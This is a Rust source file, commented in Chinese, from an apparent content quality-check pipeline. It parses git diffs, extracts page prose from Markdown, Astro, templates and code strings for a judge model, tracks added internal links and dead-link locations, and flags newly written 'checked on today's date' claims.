/// 页面文件自己写的正文字数（汉字数，其它语言词数）：frontmatter 里的文字算，import 行、代码块围栏、模板指令不算
fn page_own_parts(lines: &[String]) -> (usize, usize) {
    let (mut cjk, mut words) = (0, 0);
    let mut in_frontmatter = false;
    for t in lines {
        let t = t.trim();
        let (c, w) = if t == "---" {
            in_frontmatter = !in_frontmatter;
            (0, 0)
        } else if in_frontmatter {
            text_parts(&frontmatter_prose(t))
        } else if !t.starts_with("```") && !t.starts_with("import ") {
            text_parts(&prose_of(&strip_template_tags(t)))
        } else {
            (0, 0)
        };
        cjk += c;
        words += w;
    }
    (cjk, words)
}

/// 新页面自己的正文少于这么多字 / 词，算「壳页面」：页面文件只放一个组件（`<FilterPage slug="calories" />`），
/// 正文写在同一次改动的数据 / 代码文件里。tailcan 湿猫粮热量总表页 4 行、6 个词，正文和 FAQ 全在
/// src/data/filters.ts 新加的 calories 条目里（约 170 行），被判「新页面正文约 6 词」拦下
const SHELL_PAGE_UNITS: usize = 50;

/// 组件、布局、片段：页面的零件，不是读者打开的页面。oknax 强平计算器的表单组件
/// src/components/zh/LiquidationCalculator.astro 被当成新页面数字数（类名、脚本算成 843 个词），
/// 正文其实在 src/views/zh/tools/LiquidationPrice.astro 里
fn component_file(f: &str) -> bool {
    f.split('/').rev().skip(1).any(|s| matches!(s, "components" | "component" | "layouts" | "layout" | "partials" | "includes" | "_includes" | "snippets"))
}

/// 壳页面：Astro / HTML 这类页面文件自己几乎没有文字。Markdown 本身就是写正文的地方，只有一句话就是短，不借代码文件的字数
fn shell_page(file: &str, own_units: usize) -> bool {
    own_units < SHELL_PAGE_UNITS && !["md", "mdx", "markdown"].iter().any(|e| file.ends_with(&format!(".{e}")))
}

/// 这次新建的壳页面（见 SHELL_PAGE_UNITS）：质检时把代码 / 数据文件里新写的正文并进它一起判
pub fn shell_pages(diff: &str) -> Vec<String> {
    split_diff(diff)
        .into_iter()
        .filter(|f| f.new_file && is_page_file(&f.file) && !component_file(&f.file) && !template_page_file(&f.file))
        .filter(|f| {
            let (c, w) = page_own_parts(&f.added);
            shell_page(&f.file, c + w)
        })
        .map(|f| f.file)
        .collect()
}

pub(crate) fn is_page_file(f: &str) -> bool {
    ["md", "mdx", "markdown", "html", "htm", "tmpl", "gohtml", "astro"].iter().any(|e| f.ends_with(&format!(".{e}")))
}

/// 去掉一行里的模板指令（Go 模板 / Nunjucks / Liquid 的 {{ … }} 和 {% … %}）：它们不是给读者看的文字
fn strip_template_tags(line: &str) -> String {
    let mut out = String::new();
    let mut rest = line;
    loop {
        let open = [rest.find("{{"), rest.find("{%")].into_iter().flatten().min();
        let Some(i) = open else {
            out.push_str(rest);
            return out;
        };
        out.push_str(&rest[..i]);
        let close = if rest[i..].starts_with("{{") { "}}" } else { "%}" };
        match rest[i + 2..].find(close) {
            Some(j) => {
                out.push(' ');
                rest = &rest[i + 2 + j + 2..];
            }
            None => return out,
        }
    }
}

/// 给质检看的模板正文：输出数据的指令（`{{ .Name }}`、`{{ len .Exchanges }}`、`{{ phrases $q.Q }}`）换成
/// 〔Name〕〔Exchanges 数〕这样的数据位，控制指令（if / range / end / 赋值 / 注释 / `{% … %}`）去掉。
/// 直接去掉的话，数据驱动的模板页（币种页、交易所页）里交易所名、网络、数量、日期全成了空白，
/// 判断模型看到的是「在   家交易所上线」这种断句，必然判「空话多、具体信息少」
pub fn template_slots(line: &str) -> String {
    const CONTROL: &[&str] = &["if", "else", "end", "range", "with", "define", "block", "template", "break", "continue", "for", "endfor", "endif", "set", "include", "extends", "macro", "endmacro", "raw", "endraw", "import", "from"];
    let mut out = String::new();
    let mut rest = line;
    loop {
        let open = [rest.find("{{"), rest.find("{%")].into_iter().flatten().min();
        let Some(i) = open else {
            out.push_str(rest);
            return out;
        };
        out.push_str(&rest[..i]);
        let curly = rest[i..].starts_with("{{");
        let close = if curly { "}}" } else { "%}" };
        let Some(j) = rest[i + 2..].find(close) else { return out };
        let inner = rest[i + 2..i + 2 + j].trim().trim_start_matches('-').trim_end_matches('-').trim();
        rest = &rest[i + 2 + j + 2..];
        let first = inner.split('|').next().unwrap_or("").trim();
        let words: Vec<&str> = first.split_whitespace().collect();
        let control = !curly || inner.starts_with("/*") || inner.starts_with('#') || inner.contains(":=") || words.get(1) == Some(&"=") || words.first().is_some_and(|w| CONTROL.contains(w));
        if control || words.is_empty() {
            out.push(' ');
            continue;
        }
        if let Some(lit) = words[0].strip_prefix('"') {
            out.push_str(lit.trim_end_matches('"'));
            continue;
        }
        // 自定义函数只带字面参数（{{fee "binance" "spot_maker"}}、{{checked "binance"}}）：函数名和参数一起写出来。
        // 原来只留最后一个词，成了〔"spot_maker"〕〔"binance"〕，「最近核对：〔"binance"〕」在判断模型看来就是没写日期
        let has_field = words.iter().any(|w| {
            let w = w.trim_matches(['(', ')']);
            w.starts_with('.') || w.starts_with('$')
        });
        if !has_field && words.len() > 1 {
            let call = words.iter().map(|w| w.trim_matches(['(', ')', '"', '\''])).filter(|w| !w.is_empty()).collect::<Vec<_>>().join(" ");
            out.push_str(&format!("〔{call}〕"));
            continue;
        }
        let field = words.iter().rev().map(|w| w.trim_matches(['(', ')'])).find(|w| w.starts_with('.') || w.starts_with('$')).or(words.last().copied()).unwrap_or("");
        let mut name = field.rsplit('.').next().unwrap_or("").trim_start_matches('$').to_string();
        if name.is_empty() {
            name = "数据".into();
        }
        if words[0] == "len" {
            name.push_str(" 数");
        }
        out.push_str(&format!("〔{name}〕"));
    }
}

/// 去掉 frontmatter 分隔、HTML / JSX 标签、代码围栏后的正文文字。
fn prose_of(line: &str) -> String {
    let mut out = String::new();
    let mut in_tag = false;
    for c in line.chars() {
        match c {
            '<' => in_tag = true,
            '>' if in_tag => in_tag = false,
            _ if !in_tag => out.push(c),
            _ => {}
        }
    }
    out
}

/// frontmatter 里一行的文字：很多站点把正文写在 frontmatter 的字段里（answer、steps、faqs 这类），也算正文。
/// 只取值、不算字段名；文件名、日期、网址、标签这种单个词的值不算。
fn frontmatter_prose(line: &str) -> String {
    let t = line.trim().trim_start_matches("- ").trim();
    let key_end = t.find(':').filter(|&i| t[..i].chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-') && i > 0);
    let v = key_end.map(|i| t[i + 1..].trim()).unwrap_or(t).trim_matches(['"', '\'', '|', '>']).trim();
    let cjk = v.chars().any(|c| ('\u{4e00}'..='\u{9fff}').contains(&c) || ('\u{3040}'..='\u{30ff}').contains(&c) || ('\u{ac00}'..='\u{d7af}').contains(&c));
    if cjk || v.contains(' ') { prose_of(v) } else { String::new() }
}

/// 这次改动里值得做内容质检的页面文件：新页面，或者正文加了不少（≥ 200 字）的已有页面。删掉的不算。
/// 返回（文件路径，是不是新文件），最多 5 个。
/// 交给判断模型（Jev）质检的内容：成段正文的页面文件、代码 / 数据文件里新写的正文。
/// 构建脚本生成的文件（build_outputs）不是 AI 写的：czneo 的字体清单 serif-fonts.json 里有一长串标题用字，
/// 原来被当成「写在 JSON 里的正文」，判成空话多、和定位无关，还交回 AI 重写了一次。
pub fn quality_inputs(diff: &str, generated: &[String]) -> (Vec<(String, bool)>, Vec<(String, String)>) {
    let by_script = |f: &str| generated_by_build(f, generated);
    let files = content_page_files(diff).into_iter().filter(|(f, _)| !by_script(f)).collect();
    let code = content_code_prose(diff).into_iter().filter(|(f, _)| !by_script(f)).collect();
    (files, code)
}

/// 这次改到的全部页面文件（不管新写了多少字），用来认哪一页是任务针对的页面（见 jev_checks::target_candidates）
pub fn changed_page_files(diff: &str) -> Vec<String> {
    split_diff(diff).into_iter().filter(|f| !f.deleted && (is_page_file(&f.file) || content_doc(&f.file))).map(|f| f.file).collect()
}

pub fn content_page_files(diff: &str) -> Vec<(String, bool)> {
    split_diff(diff)
        .into_iter()
        .filter(|f| !f.deleted && (is_page_file(&f.file) || content_doc(&f.file)))
        .filter(|f| f.new_file || f.added.iter().map(|l| text_units(&prose_of(l))).sum::<usize>() >= 200)
        .map(|f| (f.file, f.new_file))
        .take(5)
        .collect()
}

/// 模板页：正文不在模板里、在代码文件里的站点（Go 模板站把页面写在 internal/*/templates/*.gohtml，文字在 *.go 里）。
pub fn template_page_file(f: &str) -> bool {
    f.ends_with(".gohtml") || f.ends_with(".tmpl") || (f.split('/').any(|s| s == "templates") && (f.ends_with(".html") || f.ends_with(".htm")))
}

/// 一行代码里字符串字面量的文字（"…"、'…'、`…`），只留像正文的（中日韩文字 4 个字起；拉丁文字带空格、6 个词起）：
/// 页面正文写在 Go 文件、语言包 JSON 里的站点，质检靠这个拿到真正给读者看的文字。
pub fn literal_prose(line: &str) -> String {
    let mut out = String::new();
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        if !matches!(c, '"' | '`' | '\'') {
            continue;
        }
        let q = c;
        let mut s = String::new();
        let mut closed = false;
        while let Some(d) = chars.next() {
            if d == '\\' && q != '`' {
                if let Some(e) = chars.next() {
                    s.push(if matches!(e, 'n' | 't') { ' ' } else { e });
                }
                continue;
            }
            if d == q {
                closed = true;
                break;
            }
            s.push(d);
        }
        let t = s.trim();
        let cjk = t.chars().any(|c| ('\u{4e00}'..='\u{9fff}').contains(&c) || ('\u{3040}'..='\u{30ff}').contains(&c) || ('\u{ac00}'..='\u{d7af}').contains(&c));
        // 中日韩文字 4 个字起算；拉丁文字要像句子（带空格、至少 6 个词），"text/plain; charset=utf-8" 这类不算
        if closed && ((cjk && text_units(t) >= 4) || (t.contains(' ') && text_units(t) >= 6)) {
            out.push_str(t);
            out.push('\n');
        }
    }
    out.trim().to_string()
}

fn content_code_ext(f: &str) -> bool {
    ["go", "json", "ts", "tsx", "js", "jsx", "mjs", "cjs", "yml", "yaml", "toml", "py", "rb", "php"].iter().any(|e| f.ends_with(&format!(".{e}")))
}

/// 依赖清单、锁文件、工具配置：里面的文字（包描述、脚本）不是页面正文
fn manifest_file(f: &str) -> bool {
    let name = f.rsplit('/').next().unwrap_or(f);
    matches!(name, "package.json" | "package-lock.json" | "tsconfig.json" | "composer.json" | "go.mod" | "go.sum" | "Cargo.toml" | "Cargo.lock" | "pyproject.toml" | "pnpm-lock.yaml")
        || name.starts_with("wrangler")
        || name.contains(".config.")
}

/// 这次改动里所有代码文件（非页面文件、非依赖清单）新加行的正文字数，不设门槛：模板页的字数下限要把它算进去
pub fn code_prose_units(diff: &str) -> (usize, usize) {
    split_diff(diff)
        .iter()
        .filter(|f| !f.deleted && content_code_ext(&f.file) && !is_page_file(&f.file) && !manifest_file(&f.file) && !test_source(&f.file) && !f.file.contains(".pilot/"))
        .flat_map(|f| f.added.iter().map(|l| text_parts(&literal_prose(l))))
        .fold((0, 0), |a, b| (a.0 + b.0, a.1 + b.1))
}

/// 这次改动里新写进代码文件的正文：Go 文件、语言包 JSON 这类里新加行的字符串文字，加起来成段（≥ 200 字 / 词）的文件。
/// 返回（文件路径，新加的正文），最多 5 个。页面文件（见 content_page_files）不算在这里。
/// 这次改动里新加的站内链接：Markdown 的 ](/x/)、HTML 的 href="/x/"，写全了本站域名的也算。返回网址路径（去掉 # 和 ?）
pub fn added_links(diff: &str, domain: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for (_, l) in added_link_lines(diff) {
        for p in site_links_in(&l, domain) {
            if !out.contains(&p) {
                out.push(p);
            }
        }
    }
    out
}

/// 这次改动里新加的、可能带站内链接的行：（文件，行）
fn added_link_lines(diff: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for f in split_diff(diff) {
        if f.deleted || f.file.starts_with(".pilot/") || f.file.contains("/.pilot/") {
            continue;
        }
        out.extend(net_added(&f).into_iter().map(|l| (f.file.clone(), l.clone())));
    }
    out
}

/// 一行里指向本站的链接路径（Markdown 的 ](/x/)、HTML 的 href="/x/"，写全了本站域名的也算；去掉 # 和 ?）
fn site_links_in(l: &str, domain: &str) -> Vec<String> {
    let hosts = [format!("https://{domain}"), format!("https://www.{domain}"), format!("http://{domain}"), format!("http://www.{domain}")];
    let mut out = Vec::new();
    for start in ["](", "href=\"", "href='"] {
        let mut rest = l;
        while let Some(i) = rest.find(start) {
            rest = &rest[i + start.len()..];
            let end = rest.find(|c: char| c == ')' || c == '"' || c == '\'' || c.is_whitespace()).unwrap_or(rest.len());
            let mut h = &rest[..end];
            for host in &hosts {
                if let Some(p) = h.strip_prefix(host.as_str()) {
                    h = if p.is_empty() { "/" } else { p };
                }
            }
            if h.starts_with('/') && !h.starts_with("//") {
                let p = h.split(['#', '?']).next().unwrap_or("").to_string();
                if !p.is_empty() {
                    out.push(p);
                }
            }
        }
    }
    out
}

/// 打不开的链接这次加在哪些地方：（文件，那一行的开头一段）。
/// clidm 互转 USDT 教程两处链到草稿页 /guides/okx-register/，交回 AI 时只给了网址，AI 删了「延伸阅读」里那处、正文里那处没看到，又卡回你这里。
pub fn link_spots(diff: &str, domain: &str, dead: &[String]) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = Vec::new();
    for (file, l) in added_link_lines(diff) {
        if site_links_in(&l, domain).iter().any(|p| dead.contains(p)) {
            let t = l.trim();
            let cut: String = t.chars().take(80).collect();
            let line = if cut.len() < t.len() { format!("{cut}…") } else { cut };
            if !out.iter().any(|(f, x)| *f == file && *x == line) {
                out.push((file, line));
            }
        }
    }
    out
}

/// 这次改动里新建的文件
pub fn new_files(diff: &str) -> Vec<String> {
    split_diff(diff).into_iter().filter(|f| f.new_file).map(|f| f.file).collect()
}

/// 代码里格式串的占位（Go / C / Python 的 %s %d %.2f %[1]s %v）换成〔数据〕数据位，%% 换回 %。
/// coingree 资金费率页的常见问题写在 funding_faq.go 里，答案是 Sprintf 填进去的实时费率：
/// 原样给判断模型看的是「%s当期 %s（每 %d 小时结算，年化约 %s）」，它看不出这里会是具体费率，
/// 判「没回答 BTC 资金费率现在多少」。换成数据位后，质检那边按模板页的写法告诉它〔…〕是生成页面时填的具体值
fn printf_slots(t: &str) -> String {
    let b: Vec<char> = t.chars().collect();
    let mut out = String::new();
    let mut i = 0;
    while i < b.len() {
        if b[i] == '%' {
            if b.get(i + 1) == Some(&'%') {
                out.push('%');
                i += 2;
                continue;
            }
            let mut j = i + 1;
            while j < b.len() && (b[j].is_ascii_digit() || "-+#. []*".contains(b[j])) && j - i < 8 {
                j += 1;
            }
            if j < b.len() && "svdfgeqxXtc".contains(b[j]) && !b[i + 1..j].contains(&' ') {
                out.push_str("〔数据〕");
                i = j + 1;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    out
}

pub fn content_code_prose(diff: &str) -> Vec<(String, String)> {
    split_diff(diff)
        .into_iter()
        .filter(|f| !f.deleted && content_code_ext(&f.file) && !is_page_file(&f.file) && !manifest_file(&f.file) && !test_source(&f.file) && !f.file.starts_with(".pilot/") && !f.file.contains("/.pilot/"))
        .filter_map(|f| {
            // 删掉的行里本来就有的字符串不算新写的：压成一行的 JSON（search-index.json）改一条，
            // 差异里整行都是「新加」，不去掉的话全站文章摘要都会被当成这次新写的正文
            let old: std::collections::HashSet<String> = f.removed.iter().flat_map(|l| literal_prose(l).lines().map(String::from).collect::<Vec<_>>()).collect();
            let text = f.added.iter().flat_map(|l| literal_prose(l).lines().map(String::from).collect::<Vec<_>>()).filter(|t| !t.is_empty() && !old.contains(t)).collect::<Vec<_>>().join("\n");
            if text_units(&text) < 200 {
                return None;
            }
            // 数据里给数字配的出处（evidence: [网址, 原文] 这类）：网址不像句子，literal_prose 不要它；
            // 不带上的话判断模型只看到一堆数字，必然说「没写来源」
            let mut links: Vec<String> = f.added.iter().flat_map(|l| literal_urls(l)).collect();
            links.dedup();
            let text = if links.is_empty() { text } else { format!("{text}\n来源链接：\n{}", links.join("\n")) };
            Some((f.file, printf_slots(&text)))
        })
        .take(5)
        .collect()
}

/// 一行代码里整个字符串就是网址的（`"https://…"`）：数据文件里写出处的地方
fn literal_urls(line: &str) -> Vec<String> {
    line.split(['"', '\'', '`']).map(str::trim).filter(|t| (t.starts_with("https://") || t.starts_with("http://")) && !t.contains(char::is_whitespace) && t.len() > 10).map(String::from).collect()
}

/// 页面源文件 → （标题，正文纯文字）：去掉代码块、import 行和 HTML 标签；标题从 frontmatter 的 title: 取，
/// frontmatter 里其它字段的文字（answer、steps、faqs 这类，见 `frontmatter_prose`）也算正文。
/// 正文截到 `max_chars` 个字符（判断模型单个问题有上下文上限）。
/// 没有开头那行 `---`、直接以几行「字段: 值」开头、再用一行 `---` 和正文隔开的 frontmatter（coingree 这类 Go 站点的写法）。
/// 是就返回 true。原来认不出：title、published、order 这几行和那行 `---` 都算进正文，标题是空的，
/// 判断模型看到的开头像是写给编辑的元数据
fn bare_front(src: &str) -> bool {
    let mut keys = 0;
    for line in src.lines().take(40) {
        let t = line.trim();
        if t == "---" {
            return keys > 0;
        }
        if t.is_empty() || (keys > 0 && (line.starts_with([' ', '\t']) || t.starts_with("- "))) {
            continue;
        }
        let key = t.split_once(':').map(|(k, _)| k).filter(|k| !k.is_empty() && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-'));
        if key.is_none() {
            return false;
        }
        keys += 1;
    }
    false
}

/// frontmatter 一行的字段名（`changes:`、列表项 `- q:` 里的 q）；不是「键: 值」的行返回 None
fn front_key(line: &str) -> Option<&str> {
    let t = line.trim().trim_start_matches("- ").trim();
    let i = t.find(':')?;
    (i > 0 && t[..i].chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')).then(|| &t[..i])
}

pub fn page_prose(src: &str, max_chars: usize) -> (String, String) {
    if let Some(r) = doc_prose(src, max_chars) {
        return r;
    }
    let mut title = String::new();
    let mut body = String::new();
    let bare = bare_front(src);
    let (mut in_front, mut in_code, mut first) = (bare, false, !bare);
    // 页首信息写在 HTML 注释里的（vibgg：`<!--` 换行 `title: …` `order: 70` `faq: yes` 换行 `-->`）和 `---` 一样当页首信息：
    // 原来只去掉了 `<!--` 那一行，`order: 70`、`faq: yes`、`-->` 当正文交给 Jev，判成「混进了写给编辑或 AI 的话」80%，标题也没取到
    let mut front_end = "---";
    let comment_front = src.lines().map(str::trim).find(|l| !l.is_empty()) == Some("<!--") && src.lines().map(str::trim).filter(|l| !l.is_empty()).nth(1).is_some_and(|l| front_key(l).is_some());
    for line in src.lines() {
        let t = line.trim();
        if first && (t == "---" || (comment_front && t == "<!--")) {
            in_front = true;
            first = false;
            if t == "<!--" {
                front_end = "-->";
            }
            continue;
        }
        if first && t.is_empty() {
            continue;
        }
        first = false;
        if in_front {
            if t == front_end {
                in_front = false;
            } else if let Some(v) = t.strip_prefix("title:") {
                title = template_slots(v.trim().trim_matches(['"', '\'']));
            } else if !t.starts_with("description:") {
                let text = frontmatter_prose(t);
                if !text.trim().is_empty() {
                    // 带上字段名：iepto 的 `changes: 2026-11-19 — Added …` 是页面上给读者看的更新记录，
                    // 去掉字段名只剩「2026-11-19 — Added mobile app sign-up steps…」，像写给编辑的提交说明，
                    // Jev 判「混进了写给编辑或 AI 的话」78%（带上字段名 43%–48%）
                    if let Some(k) = front_key(t) {
                        body.push_str(k);
                        body.push_str(": ");
                    }
                    body.push_str(text.trim());
                    body.push('\n');
                }
            }
            continue;
        }
        if t.starts_with("```") {
            in_code = !in_code;
            continue;
        }
        if in_code || t.starts_with("import ") || t.starts_with("export ") {
            continue;
        }
        let text = prose_of(&template_slots(t));
        let text = text.trim();
        if text.is_empty() {
            continue;
        }
        if title.is_empty() {
            if let Some(h) = text.strip_prefix("# ") {
                title = h.trim().to_string();
            }
        }
        body.push_str(text);
        body.push('\n');
        if body.chars().count() >= max_chars {
            body = body.chars().take(max_chars).collect();
            break;
        }
    }
    (title, body)
}

/// 一个文件在差异里的改动。
#[derive(Default, Clone)]
struct FileDiff {
    file: String,
    new_file: bool,
    deleted: bool,
    added: Vec<String>,
    removed: Vec<String>,
    /// added 里的这些下标前面隔着没改的行或另一段改动（新文件里不和上一条新加的行挨着）
    added_gaps: Vec<usize>,
    gap: bool,
    /// 每段连着的改动（中间没有没改的行）在 removed / added 里的起点
    blocks: Vec<(usize, usize)>,
    in_block: bool,
}

/// 这次真正新加的行。页面里有几段一样的代码时，git 会把没动的行显示成「删掉又加上」，这些不算新加的。
fn net_added(f: &FileDiff) -> Vec<&String> {
    let mut gone: std::collections::HashMap<&str, usize> = std::collections::HashMap::new();
    for r in &f.removed {
        *gone.entry(r.trim()).or_default() += 1;
    }
    f.added
        .iter()
        .filter(|a| match gone.get_mut(a.trim()) {
            Some(n) if *n > 0 => {
                *n -= 1;
                false
            }
            _ => true,
        })
        .collect()
}

/// 这一行是不是只改了原有内联脚本的开头标签（ucneo：给 define:vars 多传了两个值，标签折成几行）。
/// 要求：这一行只有开头标签、后面没跟代码，这个文件里加上的内联脚本开头不比删掉的多。引外站脚本不会走到这里。
fn script_opening_edited(f: &FileDiff, line: &str) -> bool {
    let opens = |l: &&String| {
        let l = l.trim_start().to_ascii_lowercase();
        l.starts_with("<script") && !l.contains("application/ld+json") && !l.contains("src=")
    };
    let t = line.trim().to_ascii_lowercase();
    t.starts_with("<script")
        && t.matches("<script").count() == 1
        && !t.contains("</script")
        && (!t.contains('>') || t.ends_with('>'))
        && f.added.iter().filter(|l| l.to_ascii_lowercase().contains("<script") && !l.contains("application/ld+json")).count() <= f.removed.iter().filter(opens).count()
}

/// 没联网的模型在这次改动里新写的「当天核对过」（「核对于 2026-12-26」「checkedAt: "2026-12-26"」）：没核对过，不能这么写。
/// `day` 是交给 AI 那天（YYYY-MM-DD）。返回「文件：那一小段」。
pub fn claimed_checks(diff: &str, day: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for f in split_diff(diff) {
        if f.deleted || f.file.ends_with(".lock") || f.file.contains(".test.") || f.file.contains("_test.") || f.file.starts_with(".pilot/") && !content_doc(&f.file) {
            continue;
        }
        // 改动前这个文件里就有的同一句（别的任务当天联网核对过）不算这次写的
        let before: Vec<String> = f.removed.iter().flat_map(|l| check_claims(l, day)).collect();
        for l in net_added(&f) {
            for c in check_claims(l, day) {
                let line = format!("{}：「{c}」", f.file);
                if !before.contains(&c) && !out.contains(&line) {
                    out.push(line);
                }
            }
        }
    }
    out
}

/// 一行里写着「`day` 这天核对过」的几小段
fn check_claims(line: &str, day: &str) -> Vec<String> {
    const ZH: &[&str] = &["核对", "核對", "核实", "核實", "核验", "核驗", "查证", "查證", "复核", "複核", "复检", "複檢"];
    const EN: &[&str] = &["checked", "verified", "reviewed"];
    const MONTHS: &[&str] = &["january", "february", "march", "april", "may", "june", "july", "august", "september", "october", "november", "december"];
    let p: Vec<usize> = day.split('-').filter_map(|x| x.parse().ok()).collect();
    let [y, m, d] = p[..] else { return Vec::new() };
    let Some(month) = m.checked_sub(1).and_then(|i| MONTHS.get(i)) else { return Vec::new() };
    let mut low = line.to_lowercase();
    for tag in ["<time datetime=", "<time>", "</time>", "<strong>", "</strong>", "<b>", "</b>", "<em>", "</em>"] {
        low = low.replace(tag, "");
    }
    let s: String = low.chars().filter(|c| !c.is_whitespace() && !matches!(c, '*' | '_' | '"' | '\'' | '`' | '\\')).collect();
    let short = &month[..3];
    let dates = [
        format!("{y}-{m:02}-{d:02}"), format!("{y}/{m:02}/{d:02}"), format!("{y}/{m}/{d}"), format!("{y}.{m:02}.{d:02}"), format!("{y}年{m}月{d}日"), format!("{y}年{m:02}月{d:02}日"),
        format!("{month}{d},{y}"), format!("{short}{d},{y}"), format!("{d}{month}{y}"), format!("{d}{short}{y}"),
    ];
    let ends = |c: char| matches!(c, '。' | '；' | ';' | '，' | ',' | '|' | '（' | '(' | '）' | ')' | '<' | '>' | '·' | '、' | '！' | '？');
    let mut out: Vec<String> = Vec::new();
    let mut seen: Vec<usize> = Vec::new();
    for date in &dates {
        for (at, _) in s.match_indices(date.as_str()) {
            let end = at + date.len();
            let digit = |c: Option<char>| c.is_some_and(|c| c.is_ascii_digit());
            if seen.contains(&at) || digit(s[..at].chars().next_back()) || digit(s[end..].chars().next()) {
                continue;
            }
            // 日期前面同一小句里紧挨着的「核对于 / 核对日期：/ checkedAt:」；中间夹着别的日期、标点就不是说这一天
            let head: String = s[..at].chars().rev().take(24).collect::<Vec<_>>().into_iter().rev().collect();
            let head = head.rsplit(ends).next().unwrap_or("");
            let named = ZH.iter().chain(EN).any(|k| {
                head.rfind(k).is_some_and(|i| {
                    let mid = &head[i + k.len()..];
                    mid.chars().count() <= 8 && !mid.starts_with("说明") && !mid.starts_with("說明") && !mid.chars().any(|c| c.is_ascii_digit()) && !head[..i].ends_with(['未', '没', '沒', '待', '需', '请', '請', '不'])
                })
            });
            // 日期后面同一小句里的「… 核对」；「… 核对于 <另一天>」不算
            let tail: String = s[end..].chars().take(30).collect();
            let tail = tail.split(ends).next().unwrap_or("");
            let after = ZH.iter().any(|k| {
                tail.find(k).is_some_and(|i| {
                    let rest = &tail[i + k.len()..];
                    !["于", "於", "自", "日期", "时间", "時間"].iter().any(|x| rest.starts_with(x)) && !tail[..i].ends_with(['未', '没', '沒', '待', '需', '请', '請', '不', '原'])
                })
            });
            if named || after {
                seen.push(at);
                let show = if named { format!("{head}{date}") } else { format!("{date}{}", tail.chars().take(16).collect::<String>()) };
                if !out.contains(&show) {
                    out.push(show);
                }
            }
        }
    }
    out
}

fn split_diff(diff: &str) -> Vec<FileDiff> {
    let mut out: Vec<FileDiff> = Vec::new();
    for line in diff.lines() {
        if let Some(rest) = line.strip_prefix("diff --git ") {
            out.push(FileDiff { file: rest.split(" b/").nth(1).unwrap_or(rest).to_string(), ..Default::default() });
            continue;
        }
        let Some(f) = out.last_mut() else { continue };
        if line.starts_with("new file mode") {
            f.new_file = true;
        } else if line.starts_with("deleted file mode") {
            f.deleted = true;
        } else if line.starts_with("@@") || line.starts_with(' ') || line.is_empty() {
            f.gap = true;
            f.in_block = false;
        } else if line.starts_with("+++") || line.starts_with("---") || line.starts_with("index ") {
        } else if line.starts_with('+') || line.starts_with('-') {
            if !std::mem::replace(&mut f.in_block, true) {
                f.blocks.push((f.removed.len(), f.added.len()));
            }
            push_change(f, line);
        }
    }
    out
}

fn push_change(f: &mut FileDiff, line: &str) {
    if let Some(a) = line.strip_prefix('+') {
        if std::mem::take(&mut f.gap) {
            f.added_gaps.push(f.added.len());
        }
        f.added.push(a.to_string());
    } else if let Some(r) = line.strip_prefix('-') {
        f.removed.push(r.to_string());
    }
}

/// 每段连着的改动：（删掉的行，加上的行）
fn change_blocks(f: &FileDiff) -> Vec<(&[String], &[String])> {
    let ends: Vec<(usize, usize)> = f.blocks.iter().skip(1).copied().chain([(f.removed.len(), f.added.len())]).collect();
    f.blocks.iter().zip(ends).map(|(&(r0, a0), (r1, a1))| (&f.removed[r0..r1], &f.added[a0..a1])).collect()
}

/// JS / TS 代码切成记号：字符串（连引号原样）、标识符 / 数字、单个标点；`//` 后面的注释不要。
/// 反引号、块注释、`/`（可能是正则）不切，交回 None
fn js_tokens(lines: &[String]) -> Option<Vec<String>> {
    let mut out = Vec::new();
    for line in lines {
        let mut chars = line.trim().chars().peekable();
        while let Some(c) = chars.next() {
            if c.is_whitespace() {
                continue;
            }
            if c == '/' && chars.peek() == Some(&'/') {
                break;
            }
            if c == '`' || c == '/' {
                return None;
            }
            if c == '\'' || c == '"' {
                let mut tok = String::from(c);
                let mut closed = false;
                while let Some(d) = chars.next() {
                    tok.push(d);
                    if d == '\\' {
                        tok.push(chars.next()?);
                    } else if d == c {
                        closed = true;
                        break;
                    }
                }
                if !closed {
                    return None;
                }
                out.push(tok);
            } else if c.is_alphanumeric() || c == '_' || c == '$' {
                let mut tok = String::from(c);
                while let Some(&d) = chars.peek().filter(|d| d.is_alphanumeric() || **d == '_' || **d == '$') {
                    tok.push(d);
                    chars.next();
                }
                out.push(tok);
            } else {
                out.push(c.to_string());
            }
        }
    }
    Some(out)
}

/// 把纯字面量的数组 / 对象（里面只有字符串、数字、true / false / null 和「键: 字面量」）从里往外收成一个 `#`。
/// 下标 `x["a"]` 不收（前面挨着标识符、括号、字符串），字面量外面的代码和字符串原样留着
fn collapse_literals(mut t: Vec<String>) -> Vec<String> {
    let lit = |s: &str| s == "#" || s.starts_with(['"', '\'']) || s.chars().next().is_some_and(|c| c.is_ascii_digit()) || matches!(s, "true" | "false" | "null");
    let key = |s: &str| s.starts_with(['"', '\'']) || s.chars().all(|c| c.is_alphanumeric() || c == '_' || c == '$');
    loop {
        let Some(j) = (0..t.len()).find(|&j| {
            (t[j] == "]" || t[j] == "}") && {
                let open = if t[j] == "]" { "[" } else { "{" };
                t[..j].iter().rposition(|x| matches!(x.as_str(), "[" | "]" | "{" | "}")).is_some_and(|i| t[i] == open)
            }
        }) else {
            return t;
        };
        let i = t[..j].iter().rposition(|x| matches!(x.as_str(), "[" | "{")).unwrap_or(0);
        let prev_ok = i == 0 || matches!(t[i - 1].as_str(), "(" | "[" | "," | "=" | ":" | "?" | "return");
        let items_ok = t[i + 1..j].split(|x| x == ",").all(|e| match e {
            [] => true,
            [v] => lit(v),
            [m, v] if m == "-" => lit(v),
            [k, c, v] if c == ":" && t[i] == "{" => key(k) && lit(v),
            _ => false,
        });
        if !(prev_ok && items_ok) {
            return t;
        }
        t.splice(i..=j, ["#".to_string()]);
    }
}

/// 一段改动只动了字面量里的数据：删掉的行和加上的行把纯字面量的数组 / 对象收起来以后，记号一个不差。
/// vsvar 的 make-og.mjs 把一行写完的 `OpenCC.CustomConverter([['賬戶', '帳戶'], …])` 拆成每组一行再加几组对照词：
/// 调用那几行单看不像数据，但调用本身没变，变的只是传进去的对照表
fn literal_only_block(removed: &[String], added: &[String]) -> bool {
    if removed.is_empty() || added.is_empty() {
        return false;
    }
    match (js_tokens(removed), js_tokens(added)) {
        (Some(r), Some(a)) => collapse_literals(r) == collapse_literals(a),
        _ => false,
    }
}

